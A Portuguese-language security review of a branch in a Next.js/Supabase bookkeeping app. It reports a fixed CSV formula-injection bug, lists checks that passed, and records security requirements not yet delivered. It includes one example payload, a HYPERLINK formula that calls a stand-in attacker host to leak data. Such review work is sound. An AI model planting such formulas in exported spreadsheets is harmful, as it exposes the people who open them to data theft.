# Revisão de segurança (A4)

Revisão do diff completo desta branch contra `main` (app/ Next.js+Drizzle+
Supabase, parser/ FastAPI, supabase/migrations/). Metodologia: identificação
de vulnerabilidades + verificação individual de cada achado contra uma
checklist de falso-positivo, reportando só o que sobrou com confiança alta.

## Achado corrigido

**CSV/formula injection no export pro contador** (`R5.7`,
`app/src/app/api/export/route.ts`) — severidade média. O CSV gerado em
`/api/export` escapava aspas mas não neutralizava um valor começando com
`= + - @` (gatilho de fórmula no Excel/Sheets/LibreOffice). O campo
`descricao` de um lançamento importado vem do texto cru do extrato
(`parser/bancos/generico.py`, texto de terceiro — quem manda um Pix/TED
controla a memo/descrição que aparece no extrato), e esse valor ia sem
alteração pro CSV. Um terceiro malicioso poderia mandar um pagamento com
descrição tipo `=HYPERLINK("http://evil.example/leak","clique")`; ao
importar o extrato e depois exportar o CSV pro contador, o Excel do
contador executaria a fórmula ao abrir o arquivo.

Corrigido extraindo o escape pra `app/src/lib/relatorios/csv.ts`
(`escaparCampoCsv`), que agora prefixa `'` quando o valor começa com
`= + - @` ou tab/CR, antes do escape de aspas de sempre. 6 testes novos em
`tests/unit/export_csv.test.ts` cobrindo cada gatilho.

## Verificado e OK (sem achado)

- **SQL injection**: toda query Drizzle usa `eq()`/`and()`/`sql` com
  template tags parametrizados — nenhuma concatenação de string crua.
- **IDOR entre tenants**: toda server action que recebe um id de outra
  tabela (`entidadeId`, `contaBancariaId`, `pessoaId`, `categoriaId`,
  `lancamentoId`, `conciliacaoId`) rebusca esse id filtrado por
  `(tenantId, id)` antes de usar — padrão `getX(tenantId, id)` consistente
  em `entidades/actions.ts`, `lancamentos/actions.ts`, `importar/actions.ts`,
  `classificacao/actions.ts`, `conciliacao/actions.ts`, e em todo
  `db/queries/*.ts`.
- **Auth bypass**: `requireUsuario()` + `middleware.ts` cobrem toda rota
  exceto `/login`; `tenantId` só vem da sessão Supabase autenticada, nunca
  de input do cliente.
- **XSS**: nenhum `dangerouslySetInnerHTML`/`eval`; todo conteúdo do usuário
  passa por JSX puro (auto-escapado pelo React).
- **Injeção de código/deserialização insegura**: `parser/` só usa
  `pdfplumber`/regex em bytes recebidos — sem subprocess, eval ou parsing
  de XML.
- **Regex a partir de input não confiável** no motor de classificação
  (`engine.ts`, `new RegExp(regra.padraoDescricao, "i")`): o único caminho
  do app pra popular `padraoDescricao` passa por `normalizar()`, que remove
  tudo que não é `\w`/espaço — não sobra metacaractere de regex pra injetar.

## Lacunas conhecidas em R6 (não corrigidas aqui — fora do escopo de "achar
e corrigir vulnerabilidade", são requisito de produto ainda não entregue)

- **R6.1 (RLS)**: `supabase/migrations/0001_schema_inicial.sql` JÁ habilita
  RLS e cria uma policy `tenant_isolation` em toda tabela com `tenant_id`
  (linhas 244-277) — isso é real e funciona se algo acessar o Postgres via
  PostgREST/anon key. **Mas não é o que protege os dados no caminho real
  desta app**: a conexão Drizzle usa `DATABASE_URL` direto (ver comentário
  em `app/src/lib/auth.ts`), que **bypassa RLS inteiramente** — quem
  protege de verdade é o filtro explícito por `tenantId` em toda query, que
  foi auditado acima. Ou seja: a policy existe como cinto-de-segurança pra
  um canal de acesso que o app não usa hoje, não como a defesa primária.
  Não mudei o Status de R6.1 em `docs/REQUISITOS.md` — só o A3 faz isso —
  mas registro aqui pra quem for reavaliar: é mais que "não atende" (a
  policy existe e é coerente), porém menos que "atende" (não é a proteção
  operante no caminho de dados de produção).
- **R6.2 (criptografia em repouso)**: nenhuma coluna sensível é cifrada em
  aplicação; a única extensão instalada é `pgcrypto`, usada só pra
  `gen_random_uuid()`, não pra `pgp_sym_encrypt`. Depende inteiramente de
  criptografia de disco do provedor (Supabase gerenciado), que este
  repositório não controla nem documenta.
- **R6.3 (política de armazenamento do PDF)**: o PDF enviado em `/importar`
  nunca é persistido — vai só em memória (`Buffer`) pro parser e é
  descartado depois de extrair os lançamentos; só `arquivo_nome` e
  `arquivo_hash` ficam em `importacoes`. Então hoje não existe "storage" de
  PDF pra ter política sobre — o requisito fica não atendido, mas por uma
  razão diferente de "faltou escrever a política": se o produto decidir
  guardar o PDF original (auditoria, reprocessamento), aí sim entra a
  política de armazenamento/retenção.
- **R6.4 (log de acesso)**: a tabela `log_acesso` já existe no schema (com
  RLS, linha 212+ da migration) mas nenhum código em `app/` grava nela —
  tabela pronta, sem uso ainda.
- **R6.5/R6.6 (retenção/expurgo, consentimento/exclusão LGPD)**: nada
  implementado.

Nenhuma mudança de Status em `docs/REQUISITOS.md` foi feita a partir desta
revisão — essa coluna é exclusiva do A3 (ver topo do arquivo); as lacunas
acima ficam documentadas aqui pra uma próxima rodada de A3 (ou o dono do
produto) decidir como refletir no Status.
